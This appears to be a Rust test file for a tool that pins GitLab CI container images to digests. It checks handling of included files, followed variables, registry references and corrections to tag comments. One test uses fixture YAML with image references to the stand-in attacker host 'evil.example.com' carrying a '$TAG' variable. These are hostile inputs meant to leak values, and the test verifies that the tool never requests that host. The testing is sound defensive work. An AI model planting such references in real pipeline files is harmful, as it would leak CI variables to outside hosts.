/// pin the model refused (an escape, D438) and one in a context file (D437).
#[tokio::test]
async fn stale_pin_of_followed_text_is_no_oracle() {
    let include = "include:\n  - project: teama/ci-lib\n    file: tag.yml\n";
    let any = digest_of("any");
    let of = |guess: &str| {
        let escaped =
            format!("{include}a:\n  image: \"evil.example.com/x\\x3a$TAG@{any}\"  # {guess}\n");
        // A variable in an image of the run file: else no pipeline is read.
        let user = format!(
            "{include}  - local: ci/ctx.yml\nvariables:\n  C: {TRUSTED}/c:1\n\
             b:\n  extends: .t\nc:\n  image: $C\n"
        );
        let ctx = format!(".t:\n  image: evil.example.com/x:$TAG@{any}  # {guess}\n");
        [
            vec![(".gitlab-ci.yml", escaped)],
            vec![(".gitlab-ci.yml", user), ("ci/ctx.yml", ctx)],
        ]
    };
    let port = regex::Regex::new(r"127\.0\.0\.1:\d+").unwrap();
    let mut seen = Vec::new();
    for guess in ["1.0-from-mars", "1.0-from-lib"] {
        for files in of(guess) {
            let files: Vec<(&str, &str)> = files.iter().map(|(f, t)| (*f, &**t)).collect();
            let flags = [&HOST[..], &["-v", "--debug"]].concat();
            let r = run(
                "stale-oracle",
                &files,
                &TAG_LIB,
                &flags,
                &StubOpts::default(),
            )
            .await;
            assert!(evil(&r).is_empty(), "{:?}", r.requests);
            let mut requests = r.requests;
            requests.sort();
            // The stub's port is the run's own.
            let stderr = port.replace_all(&r.out.stderr, "");
            assert!(stderr.contains("/tag.yml/raw"), "followed: {stderr}");
            let all = [r.out.stdout, stderr.into_owned(), requests.join("\n")].join("\n--\n");
            seen.push((r.out.code, all.replace(guess, "?")));
        }
    }
    assert_eq!(seen[0], seen[2], "an escaped pin");
    assert_eq!(seen[1], seen[3], "a context file");
}

/// `.gitlab-ci.yml` with `services: <line>`, `$V` (2.0) its own and `lib` in
/// a followed file, and the rest of a run over it under `[pin.resolve-anyway]`
/// `cases`: `<line>` after the run, and its rows.
async fn line_after(
    name: &str,
    lib: &'static [Served],
    line: &str,
    cases: &str,
) -> (String, String) {
    let head = "include:\n  - project: teama/ci-lib\n    file: tag.yml\nvariables:\n  V: \"2.0\"\n";
    let ci = format!("{head}a:\n  services: {line}\nb:\n  image: {TRUSTED}/other:$V\n");
    let anyway = format!("version = 1\n[pin.resolve-anyway]\ndifferent-artifacts = true\n{cases}");
    let files = [(".gitlab-ci.yml", &*ci), (".pin-toolkit.toml", &*anyway)];
    let global = format!("version = 1\ntrusted-registries = [\"{TRUSTED}\"]\n");
    let opts = StubOpts {
        global: Some(&global),
        ..StubOpts::default()
    };
    let flags = [&HOST[..], &["-v"]].concat();
    let r = run(name, &files, lib, &flags, &opts).await;
    assert_eq!(r.out.code, 0, "{}{}", r.out.stdout, r.out.stderr);
    let after = r.files[".gitlab-ci.yml"].lines().nth(6).expect("the line");
    let rows = (r.out.stdout.lines()).filter(|l| l.starts_with(".gitlab-ci.yml:7 "));
    let rows = rows.collect::<Vec<_>>().join("\n");
    (after["  services: ".len()..].to_string(), rows)
}

static REG_LIB: [Served; 1] = [(
    "teama/ci-lib",
    "tag.yml",
    "variables:\n  REG: registry.example.com/teama-docker-dev-local\n",
)];

/// D637 (security review 2 N5): only the tag of the image beside it stops a
/// first pin: a followed registry before a tag of the run file does not.
#[tokio::test]
async fn first_pin_beside_a_followed_registry() {
    let held = digest_of(&format!("{TRUSTED}/api:2.0"));
    let new = digest_of(&format!("{TRUSTED}/app:2.0"));
    for tag in ["$V", "2.0"] {
        let line = format!("[\"$REG/api:{tag}@{held}\", \"{TRUSTED}/app:$V\"]");
        let (after, rows) = line_after("followed-reg", &REG_LIB, &line, "").await;
        let want = line.replace("app:$V", &format!("app:$V@{new}"));
        assert_eq!(after, format!("{want}  # 2.0"), "{rows}");
    }
}

/// D620, D637 (security review 2 N6): a wrong comment is not corrected to a
/// followed tag, by a right pin or a moved one, unless case D may write that
/// tag; a bump writes it as before, with the digest it belongs to.
#[tokio::test]
async fn comment_not_corrected_to_a_followed_tag() {
    let now = digest_of(&format!("{TRUSTED}/worker:1.0-from-lib"));
    let of = |held: &str| format!("[\"{TRUSTED}/worker:$TAG@{held}\"]");
    let (old, any) = (
        digest_of(&format!("{TRUSTED}/worker:0.9")),
        digest_of("any"),
    );
    let case_d = "followed-definition = true\n";
    let table = [
        ("right", &now, "", "0.9"),
        ("right, case D", &now, case_d, "1.0-from-lib"),
        ("moved", &any, "", "0.9"),
        ("moved, case D", &any, case_d, "1.0-from-lib"),
        ("bump", &old, "", "1.0-from-lib"),
    ];
    for (name, held, cases, comment) in table {
        let (after, rows) = line_after(
            "followed-tag",
            &TAG_LIB,
            &format!("{}  # 0.9", of(held)),
            cases,
        )
        .await;
        assert_eq!(
            after,
            format!("{}  # {comment}", of(&now)),
            "{name}: {rows}"
        );
        let ok = rows.contains("  ok");
        assert_eq!(ok, name == "right", "{name}: {rows}");
    }
}
